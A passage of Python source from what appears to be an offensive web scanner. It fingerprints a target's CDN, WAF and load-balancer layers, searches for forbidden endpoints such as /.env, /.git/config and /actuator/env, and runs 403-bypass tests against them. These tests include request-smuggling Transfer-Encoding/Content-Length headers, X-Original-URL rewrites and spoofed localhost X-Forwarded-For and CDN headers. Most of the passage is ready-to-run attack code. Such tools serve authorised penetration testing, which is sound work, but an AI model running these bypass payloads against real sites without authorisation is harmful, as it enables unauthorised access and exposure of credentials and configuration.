        if 'LOAD_BALANCER' not in {layer['type'] for layer in self.stack['layers']}:
            latencies = []
            for _ in range(3):
                start = time.time()
                try:
                    self.session.get(self.target_url, timeout=5)
                    latencies.append((time.time() - start) * 1000)
                except Exception:
                    pass

            if latencies:
                jitter = max(latencies) - min(latencies)
                # Threshold dinamico da SQLite (TASK 4.7)
                lb_jitter_threshold = (
                    self.learning_db.get_prior(
                        f'traceroute.hidden_lb.jitter_threshold.{_hash_target(self.target_url)}',
                        static_fallback=100.0
                    )
                    if hasattr(self, 'learning_db') and self.learning_db else 100.0
                )
                if jitter > lb_jitter_threshold:
                    self.stack['layers'].append({
                        'type': 'LOAD_BALANCER',
                        'component': 'hidden_lb_via_timing',
                        'confidence': 40,
                        'level': 'LOW',
                        'evidence': [f'Timing jitter: {jitter:.2f}ms (threshold: {lb_jitter_threshold:.0f}ms)'],
                        'source': 'timing_heuristic',
                    })
                    self.log("HIDDEN", f"Possible hidden load balancer (jitter: {jitter:.2f}ms)", "WARNING")
    
    def _measure_latency(self) -> float:
        """Measure average latency for timing analysis"""
        latencies = []
        for _ in range(3):
            start = time.time()
            try:
                self.session.head(self.target_url, timeout=5)
                latencies.append((time.time() - start) * 1000)
            except:
                pass
        return sum(latencies) / len(latencies) if latencies else 0
    
    def correlate_stack(self):
        """
        ENHANCED: Correlate discovered layers with timing, header attribution, and responsibility.
        Example: CDN(30ms) → WAF(10ms) → Load Balancer(15ms) → Backend(45ms)
        """
        self.log("CORRELATION", "Building enhanced stack relationships...", "INFO")

        # Sort layers by typical order
        order_priority = {
            'CDN': 1, 'WAF': 2, 'API_GATEWAY': 3, 'LOAD_BALANCER': 4,
            'SERVICE_MESH': 5, 'PROXY': 6, 'CACHE': 7, 'FRAMEWORK': 8,
            'BACKEND': 9, 'DATABASE': 10, 'CMS': 11,
        }
        self.stack['layers'].sort(key=lambda x: order_priority.get(x['type'], 99))

        # Measure timing per layer (simplified - estimate based on position)
        total_latency = self._measure_latency()
        stack_sig = _build_stack_signature(self.stack['layers'])
        estimated_latencies = self._estimate_layer_latencies(total_latency, stack_sig)

        # Build enhanced correlations
        for i in range(len(self.stack['layers']) - 1):
            current = self.stack['layers'][i]
            next_layer = self.stack['layers'][i + 1]

            # Add timing information
            current_timing = estimated_latencies.get(current['type'], 0)

            # Header attribution - which layer introduced which headers
            header_attribution = self._attribute_headers(current, i)

            # Responsibility - which layer blocked/modified request
            responsibility = self._determine_responsibility(current)

            self.stack['correlations'].append({
                'from': f"{current['type']}:{current['component']}",
                'to': f"{next_layer['type']}:{next_layer['component']}",
                'relationship': 'forwards_to',
                'timing_ms': current_timing,
                'headers_added': header_attribution,
                'responsibility': responsibility
            })

        # Log the enhanced chain
        if self.stack['layers']:
            # When multiple layers share the same type (e.g. two FRAMEWORK detections),
            # divide that type's allocated latency evenly so each shows a distinct value
            # instead of both printing the same number.
            type_counts: Dict[str, int] = {}
            for layer in self.stack['layers']:
                type_counts[layer['type']] = type_counts.get(layer['type'], 0) + 1

            chain_parts = []
            for layer in self.stack['layers']:
                t = layer['type']
                timing = estimated_latencies.get(t, 0) / type_counts[t]
                chain_parts.append(f"{t}({layer['component']},{timing:.0f}ms)")
            chain = " → ".join(chain_parts)
            self.log("CORRELATION", f"Stack chain: {chain}", "SUCCESS")
            self.log("CORRELATION", f"Total latency: {total_latency:.2f}ms", "INFO")

    _STATIC_LATENCY_DISTRIBUTION = {
        'CDN':           0.20,
        'WAF':           0.08,
        'API_GATEWAY':   0.07,
        'LOAD_BALANCER': 0.10,
        'SERVICE_MESH':  0.05,
        'PROXY':         0.08,
        'CACHE':         0.02,
        'FRAMEWORK':     0.10,
        'BACKEND':       0.25,
        'DATABASE':      0.05,  # DB latency è parte del backend, non separata
        'CMS':           0.00,  # CMS è application-layer, non aggiunge latenza di rete
    }

    def _estimate_layer_latencies(self, total_latency: float,
                                   stack_sig: str = 'unknown') -> Dict[str, float]:
        """Estimate latency contribution per layer type.

        Percentages empirici; in regime dynamic vengono sostituiti con valori
        appresi da SQLite (TASK 4.8). stack_sig usato come chiave prior.
        """
        distribution = {}
        for layer_type, static_pct in self._STATIC_LATENCY_DISTRIBUTION.items():
            if hasattr(self, 'learning_db') and self.learning_db:
                distribution[layer_type] = self.learning_db.get_prior(
                    f'traceroute.latency_pct.{layer_type}.{stack_sig}',
                    static_fallback=static_pct
                )
            else:
                distribution[layer_type] = static_pct

        # Normalise to the actual layers present so totals are consistent
        present = {layer['type'] for layer in self.stack['layers']}
        subset = {k: v for k, v in distribution.items() if k in present}
        total_share = sum(subset.values()) or 1.0

        latencies = {
            k: total_latency * (v / total_share)
            for k, v in subset.items()
        }
        # Any type not in distribution gets a proportional residual
        for layer_type in present - set(distribution):
            latencies[layer_type] = total_latency * 0.05

        return latencies

    def _attribute_headers(self, layer: Dict, position: int) -> List[str]:
        """
        Determine which headers this layer likely added by dynamically 
        extracting them from the comprehensive fingerprints database.
        """
        header_attribution = []
        layer_type = layer['type'].upper()
        
        # Map layer types to fingerprint categories
        type_mapping = {
            'CDN': ['cdn_detection'],
            'WAF': ['waf_detection'],
            'LOAD_BALANCER': ['load_balancer_detection'],
            'PROXY': ['proxy_detection', 'api_gateway_detection', 'service_mesh_detection'],
            'BACKEND': ['backend_detection', 'microservice_detection', 'serverless_detection']
        }
        
        relevant_categories = type_mapping.get(layer_type, [])
        
        # Dynamically build the signature list from self.fingerprints
        for category in relevant_categories:
            if category in self.fingerprints:
                for provider in self.fingerprints[category].values():
                    # Extract from 'headers' list if available
                    if 'headers' in provider:
                        if isinstance(provider['headers'], list):
                            header_attribution.extend(provider['headers'])
                        elif isinstance(provider['headers'], dict):
                            header_attribution.extend(provider['headers'].keys())
                    
                    # Extract from 'tech_headers' (common in backend_detection)
                    if 'tech_headers' in provider:
                        header_attribution.extend(provider['tech_headers'].keys())

        # Clean and deduplicate (removing versions or values from header names)
        cleaned_headers = []
        for h in header_attribution:
            # Take only the header name part before any colon or space
            clean_name = h.split(':')[0].strip().lower()
            if clean_name and clean_name not in cleaned_headers:
                cleaned_headers.append(clean_name)
        
        return cleaned_headers

    def _determine_responsibility(self, layer: Dict) -> str:
        """Determine layer's role in request processing"""
        layer_type = layer['type']

        responsibilities = {
            'CDN': 'edge_caching',
            'WAF': 'security_filtering',
            'LOAD_BALANCER': 'traffic_distribution',
            'PROXY': 'request_forwarding',
            'BACKEND': 'application_logic'
        }

        return responsibilities.get(layer_type, 'unknown')


class ForbiddenEndpointFinder:
    """
    Finds a real 403/401 forbidden endpoint for bypass testing.
    """
    
    # Abort Phase 0 after this many consecutive network errors: it means the
    # target is unreachable / rate-limiting us, not that no endpoint exists.
    MAX_CONSECUTIVE_NETWORK_ERRORS = 10

    def __init__(self, target_url: str, session: requests.Session, rate_limiter=None):
        self.target_url = target_url.rstrip('/')
        self.session = session
        self.rate_limiter = rate_limiter or RateLimiter(requests_per_second=5.0)
        self._consecutive_net_errors = 0
        self.network_degraded = False

    def find(self, user_provided: Optional[str] = None) -> Optional[str]:
        """Find forbidden endpoint"""
        print("\n🔍 Phase 0: Finding Forbidden Endpoint for Bypass Testing")
        print("=" * 70)
        
        # If user provided one, validate it
        if user_provided:
            if self._is_truly_forbidden(user_provided):
                print(f"  ✅ User-provided endpoint validated: {user_provided}")
                return user_provided
            else:
                print(f"  ⚠️ User-provided endpoint doesn't return 403/401, searching alternatives...")
        
        # Common forbidden paths
        common_paths = [

            # Database administration
            '/phpmyadmin', '/pma', '/adminer', '/mysql', '/database',
            '/db', '/dbadmin', '/sqlmanager', '/myadmin', '/phpMyAdmin',
            '/mysqladmin', '/sql', '/db_admin', '/database_administration',
            
            # User management and authentication
            '/users', '/user', '/accounts', '/account', '/profile', '/profiles',
            '/login', '/signin', '/auth', '/authentication', '/oauth',
            '/sso', '/saml', '/ldap', '/register', '/signup',
            
            # API endpoints
            '/api', '/api/v1', '/api/v2', '/api/admin', '/api/internal',
            '/api/private', '/api/user', '/api/users', '/api/auth',
            '/api/login', '/api/admin/users', '/api/config', '/api/settings',
            '/graphql', '/graphiql', '/playground', '/altair',
            
            # Content Management Systems (CMS)
            '/wp-admin', '/wp-login.php', '/wp-content', '/wp-includes',
            '/wp-json', '/xmlrpc.php', '/wp-cron.php',
            '/drupal', '/sites/default', '/node', '/user/login',
            '/joomla', '/joomla/administrator', '/typo3', '/umbraco',
            
            # Development and staging
            '/dev', '/development', '/test', '/testing', '/stage', '/staging',
            '/debug', '/trace', '/logs', '/log', '/monitoring',
            '/health', '/status', '/info', '/version', '/build',
            
            # System directories
            '/pages', '/root', '/home', '/var', '/etc', '/tmp',
            '/uploads', '/upload', '/files', '/documents', '/media',
            '/images', '/assets', '/static', '/resources',
            '/includes', '/lib', '/libraries', '/vendor',
            '/cgi-bin', '/cgi', '/bin', '/scripts',
            
            # Backup and archive files
            '/backup', '/backups', '/bak', '/old', '/archive',
            '/dump', '/sql', '/.bak', '/backup.zip', '/backup.tar.gz',
            '/db_backup.sql', '/database.sql', '/data.sql',
            
            # Server status and monitoring
            '/server-status', '/server-info', '/status', '/stats',
            '/metrics', '/health', '/ping', '/heartbeat',
            '/actuator', '/actuator/health', '/actuator/info', '/actuator/metrics',
            '/management', '/jolokia', '/hawtio',
            
            # Framework specific endpoints
            # Spring Boot
            '/actuator', '/actuator/beans', '/actuator/env', '/actuator/configprops',
            '/actuator/mappings', '/actuator/sessions', '/actuator/shutdown',
            '/actuator/trace', '/actuator/dump', '/actuator/jolokia',
            '/actuator/logfile', '/actuator/refresh', '/actuator/restart',
            
            # Django
            '/django-admin', '/__debug__', '/admin/doc', '/admin/auth',
            
            # Laravel
            '/telescope', '/horizon', '/nova', '/log-viewer',
            
            # Node.js/Express
            '/debug', '/_debugger', '/inspector', '/profiler',
            
            # Flask
            '/admin', '/admin/login', '/_debug_toolbar',
            
            # Documentation endpoints
            '/docs', '/doc', '/documentation', '/swagger', '/swagger-ui',
            '/swagger.json', '/swagger.yaml', '/openapi.json',
            '/redoc', '/api-docs', '/apidocs', '/api/docs',
            
            # Security tools and panels
            '/security', '/firewall', '/waf', '/ids', '/ips',
            '/antivirus', '/scanner', '/audit', '/compliance',
            
            # Cloud and container specific
            '/kubernetes', '/k8s', '/docker', '/containers',
            '/pods', '/services', '/ingress', '/metrics-server',
            '/prometheus', '/grafana', '/jaeger', '/zipkin',
            
            # CI/CD and DevOps
            '/jenkins', '/bamboo', '/teamcity', '/gitlab',
            '/github', '/bitbucket', '/azure-devops', '/travis',
            '/circleci', '/drone', '/argo', '/tekton',
            
            # Specific application panels
            '/nagios', '/zabbix', '/cacti', '/munin', '/icinga',
            '/kibana', '/elasticsearch', '/logstash', '/splunk',
            '/sonarqube', '/nexus', '/artifactory', '/harbor',
            
            # E-commerce specific
            '/checkout', '/payment', '/billing', '/invoice',
            '/orders', '/cart', '/wishlist', '/customer',
            '/merchant', '/vendor', '/seller',
            
            # Communication tools
            '/mail', '/webmail', '/roundcube', '/squirrelmail',
            '/horde', '/zimbra', '/exchange', '/outlook',
            '/chat', '/slack', '/teams', '/discord',
            
            # File management
            '/filemanager', '/ftp', '/sftp', '/files', '/explorer',
            '/finder', '/directory', '/browse', '/tree',
            
            # Miscellaneous sensitive paths
            '/internal', '/intranet', '/extranet', '/partner',
            '/client', '/customer', '/member', '/premium',
            '/vip', '/executive', '/board', '/leadership',
            '/hr', '/finance', '/accounting', '/legal',
            
            # Version control and source code
            '/.svn', '/.hg', '/.bzr', '/CVS',
            '/src', '/source', '/sources', '/code',
            
            # Cache and temporary files
            '/cache', '/tmp', '/temp', '/temporary',
            '/session', '/sessions', '/var/cache', '/var/tmp',
            
            # Mobile and API gateways
            '/mobile', '/m', '/api/mobile', '/mobile-api',
            '/gateway', '/proxy', '/reverse-proxy',
            
            # Analytics and tracking
            '/analytics', '/tracking', '/stats', '/reports',
            '/dashboard', '/overview', '/summary',
            
            # Backup services
            '/backup', '/restore', '/snapshot', '/clone',
            '/export', '/import', '/migrate', '/sync',
            
            # Third-party integrations
            '/oauth2', '/openid', '/cas', '/radius',
            '/active-directory', '/ldap', '/saml2',
            '/facebook', '/google', '/twitter', '/linkedin',
            '/github', '/gitlab', '/bitbucket',
            
            # Error and debug pages
            '/error', '/errors', '/404', '/500', '/debug',
            '/trace', '/exception', '/stacktrace',
            
            # Testing and QA
            '/qa', '/quality', '/test-results', '/coverage',
            '/performance', '/load-test', '/stress-test',
            
            # Additional file extensions that might be protected
            '/.DS_Store', '/thumbs.db', '/.vscode', '/.idea',
            '/composer.json', '/package.json', '/yarn.lock',
            '/Gemfile', '/requirements.txt', '/pom.xml',
            '/build.gradle', '/Dockerfile', '/docker-compose.yml',
                        # Original admin endpoints
            '/admin', '/wp-admin', '/administrator', '/secure', '/api/admin',
            '/manage', '/console', '/portal', '/control', '/private',
            '/restricted', '/staff', '/backend', '/cpanel', '/webadmin',
            
            # Configuration and sensitive files
            '/.env', '/.env.local', '/.env.production', '/.env.backup',
            '/.git', '/.git/config', '/.gitignore', '/.gitlab-ci.yml',
            '/config', '/config.php', '/config.json', '/config.yml',
            '/configuration.php', '/wp-config.php', '/app.config',
            '/.htaccess', '/.htpasswd', '/web.config', '/robots.txt',
            '/sitemap.xml', '/.well-known'
        
        ]
        
        print(f"  🔎 Testing {len(common_paths)} common forbidden paths...")
        
        for path in common_paths:
            self.rate_limiter.wait()
            # Robust join: a path missing its leading '/' must not merge into the
            # host (e.g. target + 'Images' -> '...comImages'). Finding F (comImages).
            url = self.target_url + (path if path.startswith('/') else '/' + path)
            if self._is_truly_forbidden(url):
                print(f"  ✅ Found forbidden endpoint: {path}")
                return url
            if self.network_degraded:
                print("  ⚠️ Aborting Phase 0: repeated network errors — the target is "
                      "unreachable or rate-limiting. This is a connectivity issue, not "
                      "'no forbidden endpoint'; bypass testing will be skipped.")
                return None

        print("  ⚠️ No forbidden endpoint found - bypass testing will be limited")
        return None

    def _is_truly_forbidden(self, url: str) -> bool:
        """Check if URL returns a true 401/403 (not a redirect).

        Distinguishes network errors from a genuine non-forbidden response so the
        caller can tell "target down / rate-limiting" apart from "endpoint exists
        but isn't protected" (finding R2).
        """
        headers = {
            'User-Agent': get_random_user_agent(),
            'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8'
        }
        try:
            response = self.session.get(url, headers=headers, timeout=5, allow_redirects=False)
        except requests.exceptions.RequestException as exc:
            self._consecutive_net_errors += 1
            if self._consecutive_net_errors >= self.MAX_CONSECUTIVE_NETWORK_ERRORS:
                self.network_degraded = True
            print(f"    [debug] network error probing {url}: {exc}")
            return False
        except Exception as exc:  # unexpected, non-network error: log, don't count
            print(f"    [debug] unexpected error probing {url}: {exc}")
            return False

        # Reset the streak on any successful response.
        self._consecutive_net_errors = 0
        # True forbidden: 401 or 403 (redirects were already disabled above).
        return response.status_code in (401, 403)


class DiscrepancyTester:
    """
    Tests for parser discrepancies between stack layers.
    CRITICAL: Uses the REAL forbidden endpoint, not hardcoded paths!
    """

    def __init__(self, target_url: str, forbidden_endpoint: str, session: requests.Session, stack_analyzer: ProgressiveStackAnalyzer):
        self.target_url = target_url.rstrip('/')
        # Build full URL if only a path was passed (e.g. "/api/Users/")
        if forbidden_endpoint and not forbidden_endpoint.startswith('http'):
            self.forbidden_endpoint = self.target_url + forbidden_endpoint
        else:
            self.forbidden_endpoint = forbidden_endpoint
        self.session = session
        self.stack_analyzer = stack_analyzer
        self.discrepancies = []

        # Rate limiter to prevent overwhelming target
        self.rate_limiter = RateLimiter(requests_per_second=2.5)

        # Additional attributes for advanced tests
        self.parsed_url = urlparse(target_url)
        self.discovered_forbidden_endpoint = self.forbidden_endpoint
        self.skip_forbidden_tests = not forbidden_endpoint

        # Issue #83: Phase 3 single-request discrepancies (URL-length /
        # BOM / multiple-upgrades / cache-case) used to fire on any
        # non-matching status, flooding `discrepancies` with noise that
        # Phase 5 then validated at 0/N. We now cache the baseline status
        # for the target root and the forbidden endpoint so each check
        # can require a REAL differential vs that baseline, not just
        # "not 414 / not 400 / not 426".
        self._baseline_status_cache: dict = {}

        # Use auto-detected protocols from stack analyzer
        self.protocols = stack_analyzer.stack.get('protocols', {
            'http1': True,
            'http2': False,
            'http3': False,
            'websocket': False,
            'grpc': False
        })

        self.chain_map = {'discrepancies': self.discrepancies}  # Alias for compatibility

        # SQLite Learning System — iniettato dall'esterno (ApplicationTraceroute)
        self.learning_db = None
        self.scan_id = None

        # Pre-fetch homepage fingerprint to detect path-normalization false positives.
        # Many path variants (e.g. /admin/..) get normalised by the server to '/'
        # and return the homepage with a 200, which is NOT a real bypass.
        self._homepage_fingerprint = self._fetch_homepage_fingerprint()

        # === ADVANCED MODULES INITIALIZATION ===
        self.advanced_enabled = ADVANCED_MODULES_AVAILABLE
        self.differential_analyzer = None
        self.semantic_engine = None
        self.attack_planner = None
        self.intelligent_validator = None

        if self.advanced_enabled and forbidden_endpoint:
            try:
                print("  🧠 Initializing Advanced Bypass Engines...")

                # baseline_samples dinamico da SQLite se disponibile (TASK 4.10)
                _n_samples = 3
                if LEARNING_DB_AVAILABLE:
                    _tmp_db = LearningDB()
                    _n_samples = int(_tmp_db.get_prior(
                        f'traceroute.baseline_samples.{_hash_target(target_url)}',
                        static_fallback=3.0
                    ))
                    del _tmp_db

                # ResponseDifferentialAnalyzer with Bayesian inference
                self.differential_analyzer = ResponseDifferentialAnalyzer(
                    self.session,
                    self.forbidden_endpoint,
                    baseline_samples=_n_samples
                )

                # SemanticBypassEngine with evolutionary algorithms
                self.semantic_engine = SemanticBypassEngine()

                # GraphAttackPlanner with game theory
                self.attack_planner = GraphAttackPlanner()

                # IntelligentBypassValidator for inline confirmation of hits.
                # Shares the same session and baseline — no extra baseline requests at init.
                rps = (1.0 / self.rate_limiter.delay) if self.rate_limiter.delay > 0 else 2.0
                self.intelligent_validator = IntelligentBypassValidator(
                    session=self.session,
                    baseline_url=self.forbidden_endpoint,
                    rate_limit=rps
                )

                # Issue #78: the IntelligentBypassValidator ctor degrades
                # gracefully to "basic validation mode" when its internal
                # ResponseDifferentialAnalyzer fails to establish a baseline
                # (timeouts / connection refused on flaky targets). It
                # already prints ⚠️  / ℹ️ internally; the outer
                # unconditional "✅ initialized successfully" then
                # contradicted the preceding warning. Reflect the real
                # state instead of lying.
                validator_degraded = (
                    getattr(self.intelligent_validator,
                            'differential_analyzer', None) is None
                )
                if validator_degraded:
                    print("  🟡 Advanced engines initialized "
                          "(validation: BASIC — baseline not established)")
                else:
                    print("  ✅ Advanced engines initialized successfully")
            except Exception as e:
                print(f"  ⚠️  Advanced engines initialization failed: {str(e)}")
                self.advanced_enabled = False

    def inject_learning_db(self, learning_db, scan_id: int):
        """
        Inietta LearningDB e scan_id in questo tester e in tutti i componenti avanzati.
        Chiamato da ApplicationTraceroute dopo la costruzione (TASK 4.1, 4.2, 4.5, 4.6, 2.1).
        """
        self.learning_db = learning_db
        self.scan_id = scan_id

        if not learning_db:
            return

        stack_sig = _build_stack_signature(self.stack_analyzer.stack.get('layers', []))

        # TASK 4.1 — prior bayesiano da SQLite per BayesianBypassInference
        if self.differential_analyzer and ADVANCED_MODULES_AVAILABLE:
            prior = learning_db.get_prior(
                f'traceroute.bayesian.bypass_prior.{stack_sig}',
                static_fallback=0.05
            )
            self.differential_analyzer.bayesian_engine = BayesianBypassInference(
                prior_probability=prior
            )
            # TASK 4.6 — likelihood ratios e scan_id per record osservazioni
            self.differential_analyzer.learning_db = learning_db
            self.differential_analyzer.stack_sig = stack_sig
            self.differential_analyzer.scan_id = scan_id

        # TASK 4.2 — bypassability ceiling dinamico in SemanticBypassEngine
        if self.semantic_engine:
            self.semantic_engine.learning_db = learning_db
            self.semantic_engine._current_stack_sig = stack_sig

        # TASK 4.5 — prior dinamici GraphAttackPlanner
        if self.attack_planner:
            self.attack_planner.learning_db = learning_db
            self.attack_planner.stack_sig = stack_sig
            if hasattr(self.attack_planner, '_load_dynamic_priors'):
                self.attack_planner._load_dynamic_priors()

        # TASK 2.1 — soft-block logging in IntelligentBypassValidator
        if self.intelligent_validator:
            self.intelligent_validator.learning_db = learning_db
            self.intelligent_validator.scan_id = scan_id

    def generate_unique_markers(self) -> Dict[str, str]:
        """Generate unique markers for tracking requests"""
        import uuid
        return {
            'uuid': str(uuid.uuid4()),
            'timestamp': str(int(time.time())),
            'random': ''.join(random.choices(string.ascii_letters, k=16))
        }

    def log_discovery(self, category: str, subcategory: str, message: str):
        """Log discovery information"""
        timestamp = time.strftime('%H:%M:%S')
        print(f"    [{timestamp}] [{category}:{subcategory}] {message}")

    def send_request_with_duplicate_headers(self, method: str, url: str, headers_list: List[Tuple[str, str]], data: str = None, timeout: int = 5) -> requests.Response:
        """
        Send HTTP request with duplicate headers using PreparedRequest.

        Args:
            method: HTTP method (GET, POST, etc.)
            url: Target URL
            headers_list: List of (header_name, header_value) tuples (allows duplicates)
            data: Request body
            timeout: Request timeout

        Returns:
            Response object
        """
        req = requests.Request(method, url, data=data)
        prepared = self.session.prepare_request(req)

        # Override headers with duplicate support
        prepared.headers = requests.structures.CaseInsensitiveDict()
        for header_name, header_value in headers_list:
            if header_name in prepared.headers:
                # Append to existing header with comma separator
                prepared.headers[header_name] = f"{prepared.headers[header_name]}, {header_value}"
            else:
                prepared.headers[header_name] = header_value

        return self.session.send(prepared, timeout=timeout, verify=False, allow_redirects=False)

    def calculate_severity(self, discrepancy_type: str, response_code: int = None, context: Dict = None) -> Tuple[str, float]:
        """
        Calculate severity score for discovered discrepancy.
        Returns: (severity_level, cvss_score)

        Severity Levels:
        - CRITICAL (9.0-10.0): RCE, Auth Bypass, Full Stack Smuggling
        - HIGH (7.0-8.9): Cache Poisoning, WAF Bypass, Injection
        - MEDIUM (4.0-6.9): Header Manipulation, Encoding Confusion
        - LOW (0.1-3.9): Information Disclosure, Timing Differences
        """
        context = context or {}

        # CRITICAL Severity (9.0-10.0)
        critical_types = {
            'HTTP Smuggling': 9.8,
            'TOCTOU Race': 9.5,
            'GraphQL-REST Confusion': 9.3,
            'Container Orchestration': 9.0
        }

        # HIGH Severity (7.0-8.9)
        high_types = {
            'Protocol Tunneling': 8.5,
            'Parser State Confusion': 8.3,
            'Host Header Attack': 8.0,
            'Integer Overflow': 7.8,
            'ML WAF Evasion': 7.5,
            'Cache Key Confusion': 7.3,
            'Nested Encoding': 7.0
        }

        # MEDIUM Severity (4.0-6.9)
        medium_types = {
            'Header Confusion': 6.5,
            'Method Confusion': 6.0,
            'Parameter Pollution': 5.8,
            'Encoding Discrepancy': 5.5,
            'Unicode Confusion': 5.3,
            'Buffer Boundary': 5.0,
            'Protocol Confusion': 4.5,
            'Content-Type Confusion': 4.3
        }

        # LOW Severity (0.1-3.9)
        low_types = {
            'Path Normalization': 3.5,
            'Timing Race Condition': 3.0,
            'Parser Complexity': 2.5,
            'Encoding Confusion': 2.0,
            'TCP Fragmentation': 3.8,
            'Compression Bypass': 3.5,
            'QUIC/HTTP3': 3.0
        }

        # Base score lookup
        base_score = 0.0
        severity = "INFO"

        if discrepancy_type in critical_types:
            base_score = critical_types[discrepancy_type]
            severity = "CRITICAL"
        elif discrepancy_type in high_types:
            base_score = high_types[discrepancy_type]
            severity = "HIGH"
        elif discrepancy_type in medium_types:
            base_score = medium_types[discrepancy_type]
            severity = "MEDIUM"
        elif discrepancy_type in low_types:
            base_score = low_types[discrepancy_type]
            severity = "LOW"
        else:
            # Default for unknown types
            base_score = 5.0
            severity = "MEDIUM"

        # Adjust based on response code
        if response_code:
            if response_code == 200:
                # Full bypass - increase severity
                base_score = min(10.0, base_score + 1.5)
                if base_score >= 9.0:
                    severity = "CRITICAL"
                elif base_score >= 7.0:
                    severity = "HIGH"
            elif response_code in [500, 502, 503]:
                # Server error - might indicate vulnerability
                base_score = min(10.0, base_score + 0.5)
            elif response_code == 403:
                # Still blocked - reduce severity slightly
                base_score = max(0.1, base_score - 0.3)

        # Adjust based on context
        if context.get('admin_access'):
            base_score = min(10.0, base_score + 2.0)
            severity = "CRITICAL"

        if context.get('data_exposure'):
            base_score = min(10.0, base_score + 1.0)

        if context.get('auth_bypass'):
            base_score = min(10.0, base_score + 2.5)
            severity = "CRITICAL"

        # Ensure severity matches score
        if base_score >= 9.0:
            severity = "CRITICAL"
        elif base_score >= 7.0:
            severity = "HIGH"
        elif base_score >= 4.0:
            severity = "MEDIUM"
        else:
            severity = "LOW"

        return severity, round(base_score, 1)

    def _baseline_status_for(self, url: str) -> Optional[int]:
        """Issue #83: cached baseline status for a given URL. Used as the
        differential reference for Phase 3 single-request discrepancy
        checks. One request per unique URL, memoized on the tester.
        Returns None on connection error (caller treats as "no baseline,
        fall back to the pre-fix behaviour")."""
        if url in self._baseline_status_cache:
            return self._baseline_status_cache[url]
        try:
            r = self.session.get(url, timeout=5, allow_redirects=False)
            status = r.status_code
        except Exception:
            status = None
        self._baseline_status_cache[url] = status
        return status

    def test_all_discrepancies(self):
        """Run all discrepancy tests on the REAL forbidden endpoint - FULLY EXPANDED"""
        print("\n🧪 Phase 3: Parser Discrepancy Testing")
        print("=" * 70)

        if not self.forbidden_endpoint:
            print("  ⚠️ No forbidden endpoint available - skipping discrepancy tests")
            return

        print(f"  🎯 Target: {self.forbidden_endpoint}")
        print(f"  📊 Testing against reconstructed stack: {len(self.stack_analyzer.stack['layers'])} layers")

        # Original tests
        discrepancy_tests = [
            self.test_http_smuggling,
            self.test_unicode_confusion,
            self.test_encoding_discrepancies,
            self.test_header_confusion,
            self.test_method_confusion,
            self.test_path_normalization,
            self.test_parameter_pollution,
            self.test_tcp_fragmentation,
            self.test_compression_bomb,
            self.test_timing_race_conditions,
            # New advanced tests
            self.test_parser_state_confusion,
            self.test_buffer_boundary_discrepancies,
            self.test_nested_encoding_confusion,
            self.test_protocol_tunneling_discrepancies,
            self.test_cache_key_confusion,
            self.test_parser_backtracking_dos,
            self.test_integer_overflow_length,
            self.test_toctou_race_conditions,
            self.test_quic_http3_confusion,
            self.test_ml_waf_evasion,
            self.test_container_orchestration_bypass,
            self.test_graphql_rest_confusion,
            # Additional tests from earlier version
            self.test_protocol_confusion,
            self.test_encoding_confusion,
            self.test_content_type_confusion,
            self.test_anchor_tag_mutations,            # <a> tag mutation points (WAF bypass)
            self.test_host_header_attacks,
            # === v4.0 REVOLUTIONARY ADVANCED TESTS ===
            self.test_advanced_response_differential,  # Bayesian + Statistical
            self.test_semantic_bypass_discovery,       # NLP + Evolutionary
            self.test_graph_optimized_attack_chain     # Graph Theory + Game Theory
        ]

        for _test_idx, test in enumerate(discrepancy_tests):
            try:
                test()
            except Exception as e:
                print(f"  ❌ Error in {test.__name__}: {str(e)}")

        print(f"\n  📊 Total discrepancies found: {len(self.discrepancies)}")
        return self.discrepancies
    
    def test_header_confusion(self):
        """
        Advanced testing for header parsing discrepancies, smuggling, 
        and proxy bypass signatures.
        """
        print("\n  🔬 Testing Header Confusion & Proxy Bypasses...")

        # Each test can have a dict of headers or a list of tuples for duplicate headers
        header_tests = [
            # 1. Smuggling & Parsing Discrepancies
            {
                'name': 'TE.CL Smuggling (Chunked, Identity)',
                'headers': {'Transfer-Encoding': 'chunked, identity', 'Content-Length': '5'}
            },
            {
                'name': 'CL.TE Smuggling (Zero CL)',
                'headers': {'Content-Length': '0', 'Transfer-Encoding': 'chunked'}
            },
            {
                'name': 'Header Name Obfuscation (Tab)',
                'headers': {'X-Forwarded-For\t': '127.0.0.1'}
            },
            {
                'name': 'Header Value Obfuscation (Prefix Space)',
                'headers': {'X-Forwarded-For': ' 127.0.0.1'}
            },
            {
                'name': 'Case Sensitivity Test',
                'headers': {'tRaNsFeR-eNcOdInG': 'chunked'}
            },

            # 2. Path & URL Rewrite Bypasses
            {
                'name': 'X-Original-URL Bypass',
                'headers': {'X-Original-URL': self.forbidden_endpoint.split(self.target_url)[-1]}
            },
            {
                'name': 'X-Rewrite-URL Bypass',
                'headers': {'X-Rewrite-URL': self.forbidden_endpoint.split(self.target_url)[-1]}
            },
            {
                'name': 'X-Forwarded-Server Override',
                'headers': {'X-Forwarded-Server': 'localhost'}
            },

            # 3. IP/Identity Spoofing
            {
                'name': 'Multi-Proxy Chain Spoofing',
                'headers': {
                    'X-Forwarded-For': '127.0.0.1, 10.0.0.1, 192.168.1.1',
                    'X-Real-IP': '127.0.0.1',
                    'Client-IP': '127.0.0.1'
                }
            },
            {
                'name': 'Source IP Confusion',
                'headers': {
                    'X-Originating-IP': '127.0.0.1',
                    'X-Remote-IP': '127.0.0.1',
                    'X-Remote-Addr': '127.0.0.1',
                    'X-Client-IP': '127.0.0.1',
                    'True-Client-IP': '127.0.0.1'
                }
            },

            # 4. Hop-by-Hop Header Manipulation
            {
                'name': 'Connection-based Header Dropping',
                'headers': {
                    'Connection': 'close, X-Forwarded-For',
                    'X-Forwarded-For': '127.0.0.1'
                }
            },
            {
                'name': 'Hop-by-Hop Te Manipulation',
                'headers': {'Connection': 'TE', 'TE': 'trailers'}
            },

            # 5. Infrastructure Specific Confusion
            {
                'name': 'Cloudflare Internal Bypass Attempt',
                'headers': {'CF-Connecting-IP': '127.0.0.1', 'X-Forwarded-Proto': 'http'}
            },
            {
                'name': 'Akamai Network-Override',
                'headers': {'Akamai-Origin-Hop': '1', 'X-Akamai-Edge-Check': 'true'}
            },
            {
                'name': 'Fastly Debug Bypass',
                'headers': {'Fastly-Debug': '1', 'X-Timer': 'S1'}
            },

            # 6. Content-Type Confusion (Using variations instead of duplicate keys)
            {
                'name': 'Content-Type Multiplexing',
                'headers': {
                    'Content-Type': 'application/json',
                    'content-type': 'application/x-www-form-urlencoded'
                }
            },

            # 7. Protocol Downgrade/Upgrade Confusion
            {
                'name': 'Upgrade-Insecure-Requests',
